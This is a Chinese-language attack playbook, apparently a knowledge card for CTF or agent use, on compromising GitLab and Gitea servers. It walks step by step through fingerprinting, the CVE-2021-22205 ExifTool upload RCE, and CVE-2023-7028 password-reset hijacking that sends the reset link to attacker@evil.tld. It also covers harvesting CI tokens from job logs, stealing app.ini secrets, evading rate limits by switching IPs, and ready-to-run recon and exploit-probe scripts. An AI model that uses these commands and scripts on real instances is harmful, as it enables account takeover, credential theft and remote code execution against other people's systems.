---
title: GitLab 与 Gitea 代码托管服务端的未授权面、账号接管与 RCE
categories: ["web"]
topics: ["gitlab", "gitea", "cve-2021-22205", "cve-2023-7028", "ci-token"]
signals: ["_gitlab_session", "api/v4/projects", "users/password 数组注入", "gitea api/v1/version", "app.ini"]
load_when: 目标暴露 GitLab 或 Gitea 服务端（而非仅有 .git 目录泄露），需要判定版本、枚举仓库、接管账号或拿到 CI 凭据时载入
---

> **适用版本**：GitLab 13.x–16.7.1（CVE-2021-22205 / CVE-2023-7028）、Gitea 1.5–1.7.5（历史 RCE）与现代 1.2x 配置面
> **最后更新**：2026-12-06
> **覆盖**：GitLab 指纹与版本判定、ExifTool 未授权 RCE、密码重置数组注入接管、API/CI 变量泄露、Gitea `app.ini` 与历史 RCE
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`Set-Cookie` 里有 `_gitlab_session`，或页面标题/页脚出现 `GitLab Community Edition` / `GitLab Enterprise Edition`；Gitea 则是 `/api/v1/version` 直接吐 JSON，页脚写 `Powered by Gitea`。**先确认是「服务端」而不是「.git 目录泄露」**——后者属于 `knowledge/web-git-exposure.md`，本卡不讲源码还原。

```bash
# 1) GitLab 指纹
curl -s -i http://TARGET/ | grep -iE 'set-cookie|gitlab'
curl -s http://TARGET/users/sign_in | grep -oE 'GitLab (Community|Enterprise) Edition[^<]*'
curl -s http://TARGET/help | grep -oE 'GitLab[^<]{0,40}'
# 2) 版本判定（多路交叉，单一来源会骗人）
curl -s http://TARGET/api/v4/version            # 通常需 PRIVATE-TOKEN
curl -s http://TARGET/-/version                 # 部分部署/版本才有，需实测
curl -s http://TARGET/api/v4/metadata | jq '.version'   # 需认证
curl -s http://TARGET/assets/ | head -5         # webpack 文件名 hash 可对版本
# 3) 未授权枚举
curl -s 'http://TARGET/api/v4/projects?per_page=100' | jq '.[] | {path_with_namespace,visibility}'
curl -s 'http://TARGET/explore/projects?sort=latest_activity_desc' | grep -oE 'href="/[^"/]+/[^"]+"' | head
curl -s 'http://TARGET/explore/snippets' | grep -oE '/-/snippets/[0-9]+' | head
# 4) Gitea
curl -s http://TARGET/api/v1/version | jq .
curl -s 'http://TARGET/api/v1/repos/search?limit=50' | jq '.data[] | {full_name,private}'
# 5) 明确的泄露路径
curl -s http://TARGET/uploads/   # 目录可列时有惊喜
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/.gitlab-ci.yml
```

| 现象 | 推断 |
| --- | --- |
| 响应头有 `_gitlab_session`，`/users/sign_in` 可访问 | GitLab Web 存活，优先试 CVE-2023-7028（密码重置数组注入） |
| `/api/v4/projects` 匿名返回项目列表 | 实例允许公开项目，CI 变量与 `.gitlab-ci.yml` 是第一批取证目标 |
| `/api/v4/version` 401 但 `/help` 页脚有版本号 | 版本靠页脚/静态资源 hash 交叉确认，别信单一 endpoint |
| 上传接口接受 `.jpg` 且返回 `markdown` 字段 | 进入 CVE-2021-22205 的 ExifTool 面，需构造 DjVu 段 |
| `/-/snippets` 可匿名浏览且内容含 `token`/`password` | 直接拿凭据，转 CI 变量与 runner |
| Gitea `/api/v1/version` 返回 1.2x 且 `/api/v1/user` 匿名 200 | 现代 Gitea 未授权面主要是枚举，RCE 需配置/CI 侧 |
| 能读到 `app.ini` | `SECRET_KEY` / `INTERNAL_TOKEN` / `[database] PASSWD` 全部到手，等价管理员 |

## 核心知识点

### GitLab 的认证结构与版本判定

GitLab 用 Rails + Workhorse。Web 会话是 `_gitlab_session` cookie（Rails session），API 走 `PRIVATE-TOKEN` 头或 OAuth2 token，个人访问令牌形如 `glpat-` 前缀（2021 后）。版本判定的可靠顺序：

1. `GET /api/v4/version` 与 `/api/v4/metadata`——需要 token，但一旦有低权 token 就是权威值；
2. `/help` 页面与页脚的 `GitLab X.Y.Z` 文案；
3. `/assets/webpack/` 下打包文件名 hash，可对 gitlab 版本库反查；
4. `/-/version` 只在部分版本/部署存在，**需实测**，不要当成通用指纹。

`/api/v4/projects` 的匿名可见性取决于实例的 `restricted_visibility_levels`（默认允许 public），而 `/explore/projects`、`/explore/snippets`、公开用户 profile 都是匿名可读的枚举面。

### CVE-2021-22205：ExifTool 参数注入 RCE

GitLab 把用户上传的图片交给 ExifTool 解析元数据，而 ExifTool 在处理 DjVu 文件时存在表达式求值——构造一个 `.jpg`（内容实为 DjVu）即可让 ExifTool 执行 `eval`，等价于在 GitLab 容器内命令执行。厂商在 2021-04-14 的 13.10.3 / 13.9.6 / 13.8.8 中修复，随后于 2021-09-21 把严重性上调到 10.0 并明确**可未授权触达**（最初描述为需认证），2021-11-01 Rapid7 报告了在野利用。

```text
POST /uploads/user        （推荐；带 /users/sign_in 页里的 authenticity_token）
Content-Type: multipart/form-data
file=@poc.jpg             （#<DjVu 头 ii/MM + eval 段>）
-> 200 {"link": {"url": "/uploads/-/system/user/..."}}
```

不同版本 Workhorse 的鉴权顺序不同，端点是否在无会话下可达**需实测**；同一漏洞族也存在于 `/uploads/` 的其他资源类型上。判据是响应里回显的 `link.url`——说明文件已被处理。

### CVE-2023-7028：密码重置发到攻击者邮箱

GitLab 16.1.0 引入的回归，修复于 16.7.2 / 16.6.4 / 16.5.6，CVSS 10.0。`POST /users/password` 的 `user[email]` 本应是标量，实现里接受数组，于是 GitLab 会**同时**向数组里的所有地址发送重置链接——包括一封发到攻击者控制的、**未经校验**的邮箱。受害者点开（或攻击者自己点开收到的链接）即可设置新密码，直接接管账号；对管理员账号就是实例失守。

```text
POST /users/password
user[email][]=victim@corp.tld&user[email][]=attacker@evil.tld
-> 302/200（无论成功与否都相似，靠邮件判断）
```

前提：知道受害者邮箱，且账号已绑定邮箱。响应本身不区分成败，必须靠攻击者邮箱是否收到邮件来判定。

### CI 凭据：`PRIVATE-TOKEN`、`CI_JOB_TOKEN` 与变量

拿到任意低权账号（甚至只读）后，价值往往在 CI 侧：

- 项目 `Settings → CI/CD → Variables` 里的变量会被注入 job 环境；`masked` 变量在日志里被替换成 `[MASKED]`，但 `CI_DEBUG_TRACE=true` 或 `printenv` 到 artifact 里会原样落盘；
- `CI_JOB_TOKEN` 是 job 内短期令牌，可调 `/api/v4/jobs` 相关受限接口，配合 `trigger` 变量可跨项目；
- 仓库里的 `/.gitlab-ci.yml` 常含部署凭据、`SSH_PRIVATE_KEY`、`AWS_*`；
- `script:` 直接就是 shell，能改 `.gitlab-ci.yml`（或提 MR 让流水线跑分支）就能在 runner 上执行——这条与 `knowledge/web-cicd-supply-chain.md` 的供应链内容重叠，本卡只引用不复述。

`GET /api/v4/projects/:id/variables` 需要 Maintainer 权限；但 `GET /api/v4/projects/:id/pipelines/:pid/jobs` 在 Reporter 权限下常可读，job 日志是抓 token 的主战场。

### Gitea：`app.ini` 是全域密钥

Gitea 的配置在 `custom/conf/app.ini`（Docker 官方镜像里是 `/etc/gitea/app.ini` 或数据卷 `gitea/conf/app.ini`）。里面的关键项：

| 配置项 | 作用 | 拿到后能做什么 |
| --- | --- | --- |
| `[security] SECRET_KEY` | 加密/签名内部状态 | 伪造部分内部凭据、破解存储的 token |
| `[security] INTERNAL_TOKEN` | 服务间 API 调用 | 以内部身份调 API |
| `[oauth2] JWT_SECRET` | OAuth2 token 签名 | 伪造任意用户 access token |
| `[database] PASSWD` | DB 口令 | 直连数据库改用户/看私有仓库 |
| `[server] ROOT_URL` / `LFS_JWT_SECRET` | LFS 与回调 | LFS 对象读取、回调 SSRF |

Gitea `/api/v1/*` 的匿名面主要是 `version`、`repos/search`、`users/:name`、`repos/:owner/:repo`（公开仓库）。历史上有两条实打实的 RCE：CVE-2018-18926（<1.5.4，session ID 校验不严 → 代码执行）与 CVE-2019-11229（<1.7.6 及 1.8.x <1.8-RC3，镜像仓库 URL 处理不当 → RCE）。现代版本（1.20+）主要靠「配置文件泄露 + Actions/Webhook 注入」，具体 CVE 需按版本另查。

## 攻击链与解题流程

### Step 1 确认服务端与版本

**目的**：区分「.git 泄露」与「GitLab/Gitea 服务端」，并把版本钉死到补丁级别。

**命令**

```bash
curl -s -i http://TARGET/users/sign_in | grep -iE 'set-cookie|GitLab'
curl -s http://TARGET/help | grep -oE 'GitLab [0-9]+\.[0-9]+\.[0-9]+'
curl -s http://TARGET/api/v1/version | jq -r .version      # Gitea
```

**失败分支**：`/users/sign_in` 404 但首页像 GitLab，说明部署在子路径（如 `/gitlab/`），按 `Location` 与 `/assets/` 的真实前缀换算；版本三路全失败时用静态资源 hash 反查。

### Step 2 匿名枚举仓库与片段

**目的**：在不触发任何告警的前提下，把公开面里的凭据捞干净。

**命令**

```bash
curl -s 'http://TARGET/api/v4/projects?per_page=100&order_by=last_activity_at' \
  | jq -r '.[] | "\(.id)\t\(.path_with_namespace)\t\(.visibility)"'
curl -s 'http://TARGET/api/v4/projects/1/repository/tree?recursive=true&per_page=100' | jq -r '.[].path'
curl -s 'http://TARGET/explore/snippets' | grep -oE '/-/snippets/[0-9]+' | sort -u
```

**失败分支**：`{"message":"401 Unauthorized"}` 表示实例禁用了公开 API（`restricted_visibility_levels` 含 public），转 `/explore` HTML 抓，再不行就进 Step 3 拿账号。

### Step 3 密码重置数组注入接管账号

**目的**：用一个邮箱地址换一个有效账号，成本最低的入口。

**命令**

```bash
curl -s -X POST http://TARGET/users/password \
  -d 'user[email][]=victim@corp.tld&user[email][]=attacker@evil.tld' \
  -H 'Content-Type: application/x-www-form-urlencoded' -i | head -20
# 攻击者邮箱收到链接后，取 reset_password_token 再提交新密码
curl -s -X PUT 'http://TARGET/users/password' \
  -d 'user[reset_password_token]=<token>&user[password]=P@ssw0rd!&user[password_confirmation]=P@ssw0rd!'
```

**失败分支**：只收到一封（或零封）说明已打补丁（≥16.7.2）；返回 429 是限流，换 IP 或等窗口；若目标开启了「仅管理员可重置」，转 Step 4。

### Step 4 上传接口打 ExifTool

**目的**：在不掌握任何账号时直接拿命令执行。

**命令**

```bash
# 1) 取 CSRF token（无会话时也常能取到）
curl -s -c jar.txt http://TARGET/users/sign_in | grep -oE 'name="authenticity_token" value="[^"]+"'
# 2) 上传构造好的 .jpg
curl -s -b jar.txt -X POST http://TARGET/uploads/user \
  -F "file=@poc.jpg;type=image/jpeg" -H 'X-CSRF-Token: <token>'
```

**失败分支**：302 到登录页说明必须认证（Workhorse 鉴权已前置），改走「先 Step 3 拿账号再上传」；返回 `{"message":"invalid image"}` 说明 ExifTool 已修或 payload 的 DjVu 头不合法，重新生成并把 `ii`/`MM` 魔数与 `eval` 段对齐。

### Step 5 从 CI 与 job 日志捞令牌

**目的**：把「一个只读账号」升级成「跨项目与 runner 的执行权」。

**命令**

```bash
curl -s -H "PRIVATE-TOKEN: $T" 'http://TARGET/api/v4/projects/1/pipelines?per_page=20' | jq '.[].id'
curl -s -H "PRIVATE-TOKEN: $T" 'http://TARGET/api/v4/projects/1/pipelines/123/jobs' | jq '.[].id'
curl -s -H "PRIVATE-TOKEN: $T" 'http://TARGET/api/v4/projects/1/jobs/456/trace' | grep -iE 'token|secret|password|key'
```

**失败分支**：403 说明权限不足（需 Reporter 以上）；trace 返回空是日志已轮转，转 `artifacts` 下载（`/api/v4/projects/1/jobs/456/artifacts`）。

### Step 6 Gitea 侧：配置泄露与历史 RCE

**目的**：Gitea 没有 GitLab 那样的预认证 RCE 时，走「读配置 → 伪造 token」或「命中历史 RCE」。

**命令**

```bash
curl -s http://TARGET/api/v1/version | jq -r .version
# 目标版本 <1.7.6 时试 CVE-2019-11229（镜像仓库 URL 注入）
curl -s -X POST http://TARGET/api/v1/repos/migrate -H "Authorization: token $T" \
  -H 'Content-Type: application/json' -d '{"clone_addr":"<恶意 URL>","repo_name":"x","uid":1}'
```

**失败分支**：`/api/v1/repos/migrate` 401 需 token，先用 Step 3 式账号接管或找泄露的 `app.ini`；现代版本该参数已被清洗，只能靠配置文件与 Actions 注入。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| GitLab 部署在子路径 | 首页 404 但 `/gitlab/users/sign_in` 200 | 所有 API 前缀跟着变，`/gitlab/api/v4/...` |
| 公开 API 被禁 | `/api/v4/projects` 401 但 `/explore` 可读 | 用 HTML 抓项目路径，再逐个试 `/api/v4/projects/:urlencoded_path` |
| 密码重置限流 | Step 3 返回 429 | 换出口 IP、换 `User-Agent`，或改用 `/-/snippets` 里的凭据 |
| 账号需邮箱确认 | 注册后无法登录 | 目标开放注册时用一次性邮箱，或找 SMTP 配置泄露后自建收信 |
| 上传必须认证 | `/uploads/user` 302 | 先拿任意账号；GitLab 的 issue/MR 附件上传也能触发 ExifTool |
| `CI_DEBUG_TRACE` 开启 | job 日志里出现 `+ export` 全量环境 | 直接 grep `MASKED` 之外的变量，token 常在 |
| Gitea 现代版 | `/api/v1/version` ≥1.20 | 历史 RCE 失效，转 `app.ini` 泄露、Webhook SSRF、Actions `run:` 注入 |
| Gitea Actions 可写 | 能提 PR 或改 workflow | `run:` 在 runner 上执行，等同 GitLab CI 的 `script:` |
| Runner 注册令牌泄露 | `GET /api/v4/runners/all` 可读 | 注册恶意 runner 后劫持流水线（引用 `knowledge/web-cicd-supply-chain.md`） |
| 只读账号看到私有仓库 | 账号被加入 group | 优先找 `Settings → Repository → Deploy tokens` 与 `Package Registry` 凭据 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| `curl` | ≥7.86 | 全部 HTTP 交互 | 表单用 `--data-urlencode` 避免 `[` `]` 被转义 |
| `python3` + `requests` | ≥3.9 / ≥2.28 | 批量枚举与 token 校验 | 并发别超过 5，GitLab 有 rack-attack |
| `gitlab-rails`/`git` | 任意 | 有 shell 时读 `config/secrets.yml` 与 `gitlab.rb` | 容器内 `/var/opt/gitlab/gitlab-rails/etc/secrets.yml` |
| `exiftool` | ≥12 | 本地验证 DjVu payload 是否被解析 | 只用于自测，不要在目标上跑 |
| `jq` | ≥1.6 | 解析 API 响应 | `/api/v4/projects` 是数组，不是对象 |

```bash
#!/usr/bin/env bash
# gitlab_recon.sh —— 匿名面枚举：版本、公开项目、片段、CI 配置
# 用法: ./gitlab_recon.sh http://target
B=$1
echo "== 指纹 =="
curl -s -i "$B/users/sign_in" | grep -iE '^set-cookie|gitlab' | head -5
echo "== 版本 =="
curl -s "$B/help" | grep -oE 'GitLab[^<]{0,30}' | head -3
echo "== 公开项目 =="
curl -s "$B/api/v4/projects?per_page=100" \
  | jq -r '.[]? | "\(.id)\t\(.path_with_namespace)\t\(.visibility)"' 2>/dev/null | head -20
echo "== 公开片段 =="
curl -s "$B/explore/snippets" | grep -oE '/-/snippets/[0-9]+' | sort -u | head -10
echo "== 各项目 CI 配置 =="
for p in $(curl -s "$B/api/v4/projects?per_page=20" | jq -r '.[]?.id' 2>/dev/null); do
  echo "--- project $p ---"
  curl -s "$B/api/v4/projects/$p/repository/files/.gitlab-ci.yml/raw?ref=main" | head -40
done
```

```python
#!/usr/bin/env python3
# gitlab_reset_probe.py —— CVE-2023-7028 探测：判断是否接受 user[email][] 数组
# 用法: python3 gitlab_reset_probe.py http://target victim@corp.tld attacker@evil.tld
import sys, requests

BASE, VICTIM, ATTACKER = sys.argv[1].rstrip("/"), sys.argv[2], sys.argv[3]
s = requests.Session()
r = s.post(f"{BASE}/users/password",
           data={"user[email][]": [VICTIM, ATTACKER]},
           headers={"Content-Type": "application/x-www-form-urlencoded"},
           timeout=15, allow_redirects=False)
print("[*] status:", r.status_code)
print("[*] location:", r.headers.get("Location"))
print("[i] 判定只能靠 attacker 邮箱是否收到重置邮件；200/302 本身不区分成败")
print("[i] 若只收到一封或零封 -> 已修复(>=16.7.2) 或 victim 邮箱未绑定")
```

```bash
#!/usr/bin/env bash
# gitea_recon.sh —— Gitea 匿名面：版本、仓库、用户、配置泄露点
# 用法: ./gitea_recon.sh http://target
B=$1
curl -s "$B/api/v1/version" | jq -r '.version'
curl -s "$B/api/v1/repos/search?limit=50" | jq -r '.data[]? | "\(.full_name)\t\(.private)\t\(.updated_at)"'
curl -s "$B/api/v1/users/search?limit=20" | jq -r '.data[]? | .login'
for p in /etc/gitea/app.ini /custom/conf/app.ini /app/gitea/conf/app.ini; do
  code=$(curl -s -o /dev/null -w '%{http_code}' "$B$p")
  echo "  $p -> $code"
done
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 `.git` 泄露当 GitLab 服务端 | 只有 `/.git/HEAD` 可读，`/users/sign_in` 404 | 出现 `_gitlab_session` 或 `Powered by Gitea` 才是服务端；.git 转 `web-git-exposure.md` |
| 信 `/-/version` 当通用指纹 | 大量实例 404 | 需实测；优先 `/help`、`/api/v4/version`、静态资源 hash |
| 重置邮件数组写成 `user[email]`（不带 `[]`） | 只发一封，误判为已修复 | 必须带 `[]`；部分客户端会把 `[]` 丢掉，用 `--data-urlencode` |
| 认为重置成功与否看状态码 | 两种结果都返回相同 302/200 | 只能看攻击者邮箱收信；接口设计上不区分 |
| ExifTool payload 用了普通 JPEG | `/uploads/user` 返回 `invalid image` | 文件头须是 DjVu（`AT&TFORM` 或 `ii`/`MM` 魔数），扩展名仍为 `.jpg` |
| CSRF token 过期 | 上传 422 `Invalid authenticity token` | 同一 session 内先 GET 后 POST，`-c/-b` 必须共用 cookie jar |
| `PRIVATE-TOKEN` 与 `Authorization: Bearer` 混用 | 401 但 token 本身有效 | 个人令牌用 `PRIVATE-TOKEN` 头；OAuth2/JWT 用 `Authorization: Bearer` |
| job trace 返回空 | `/jobs/:id/trace` 200 但内容为空 | 日志已轮转或 `trace` 被清；改下 artifacts 或换更近的 pipeline |
| Gitea 的 `app.ini` 路径猜错 | 全部 404 | 官方 Docker 镜像默认 `/data/gitea/conf/app.ini`，源码部署是 `custom/conf/app.ini` |

## 进阶方向

- GitLab 的 `secrets.yml`（`/var/opt/gitlab/gitlab-rails/etc/secrets.yml`）含 `secret_key_base` 与 `otp_key_base`，可伪造 Rails session 与 2FA。
- `gitlab.rb` 里的 `gitlab_rails['smtp_*']` 可用于钓鱼与重置链路补完。
- Gitea 的 LFS JWT 与 `LFS_JWT_SECRET`：拿到后可直读私有仓库 LFS 对象，绕过仓库权限。
- Package Registry 与 Container Registry 的匿名拉取：镜像层里常有生产配置与私钥。
- Webhook SSRF：Gitea/GitLab 的 webhook 测试功能可打内网，与 `knowledge/web-ssrf.md` 联动。
- 与 `knowledge/web-cicd-supply-chain.md` 的交叉：runner 注册令牌、`CI_JOB_TOKEN` 的跨项目边界、OIDC 到云的角色扮演。

## 参考来源

- NVD：CVE-2021-22205（GitLab ExifTool 未授权 RCE，修复于 13.10.3 / 13.9.6 / 13.8.8）：<https://nvd.nist.gov/vuln/detail/CVE-2021-22205>（访问于 2026-12-06）
- NVD：CVE-2023-7028（GitLab 密码重置邮件发往未校验地址，修复于 16.7.2 / 16.6.4 / 16.5.6）：<https://nvd.nist.gov/vuln/detail/CVE-2023-7028>（访问于 2026-12-06）
- GitLab REST API 文档（projects / pipelines / jobs 端点与鉴权头）：<https://docs.gitlab.com/ee/api/rest/>（访问于 2026-12-06）
- GitLab CI 预定义变量（`CI_JOB_TOKEN`、`CI_DEBUG_TRACE` 语义）：<https://docs.gitlab.com/ee/ci/variables/predefined_variables.html>（访问于 2026-12-06）
- GitLab 安全 FAQ（漏洞披露与补丁版本索引）：<https://about.gitlab.com/security/faq/>（访问于 2026-12-06）
- Gitea 配置手册（`app.ini` 的 `SECRET_KEY` / `INTERNAL_TOKEN` / `JWT_SECRET` 项）：<https://docs.gitea.com/administration/config-cheat-sheet>（访问于 2026-12-06）
- NVD：CVE-2019-11229（Gitea <1.7.6 镜像仓库 URL 处理导致 RCE）：<https://nvd.nist.gov/vuln/detail/CVE-2019-11229>（访问于 2026-12-06）
- Packet Storm：Gitea 1.7.5 远程代码执行利用（CVE-2019-11229）：<http://packetstormsecurity.com/files/160833/Gitea-1.7.5-Remote-Code-Execution.html>（访问于 2026-12-06）
